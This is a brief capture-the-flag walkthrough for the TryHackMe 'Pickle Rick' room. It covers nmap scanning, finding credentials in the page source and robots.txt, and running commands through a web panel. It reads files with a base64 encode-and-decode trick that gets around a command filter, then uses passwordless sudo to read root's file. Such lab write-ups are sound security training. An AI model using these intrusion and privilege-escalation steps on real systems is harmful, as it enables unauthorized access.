[Pickle_Rick_TryHackMe](https://tryhackme.com/room/picklerick)

# Pickle_Rick Room

As it says it self it's a **webserver** so we can check on what port the website runs with nmap

    nmap -Pn -vv <target_ip>

After that open the website in the browser 

    http://<targert_ip>:<port>

### Index.html:

  Check source code for Username
  Now its better if you run a program like dirbuster but you can do some diging yourself

### Robots.txt:

  Always check if there is a robots.txt
  The thing you found is the password for the login page


After that go to the login page `http://<ip>/login.php`
You can now execute commands on the machine
try `ls` to see what files exist

### First_Ingredient:

  To see the content of the current directory type:

    base64 Sup3rS3cretPickl3Ingred.txt | base64 --decode    

The second ingridiant is in another directory, you can `ls ../..` and see what other directories exist
The file we want is in user rick `../../../home/rick/`
So..

### Second_Ingrediant:

    base64 ../../../home/rick/'second ingredients' | base64 --decode

Now The third ingr is in the root directory
But dont worry theres no pass for sudo and you can check it if you do: 

  `sudo -l `

    Output:
        Matching Defaults entries for www-data on ip-10-10-81-23.eu-west-1.compute.internal:
        env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

        User www-data may run the following commands on ip-10-10-81-23.eu-west-1.compute.internal:
        **(ALL) NOPASSWD: ALL**

Now that we know (we could know from the beginning) we can use sudo..

### Third_And_Final_Ingrediant:

    sudo base64 ../../../root/3rd.txt | base64 --decode


And you are done!

Follow me -_-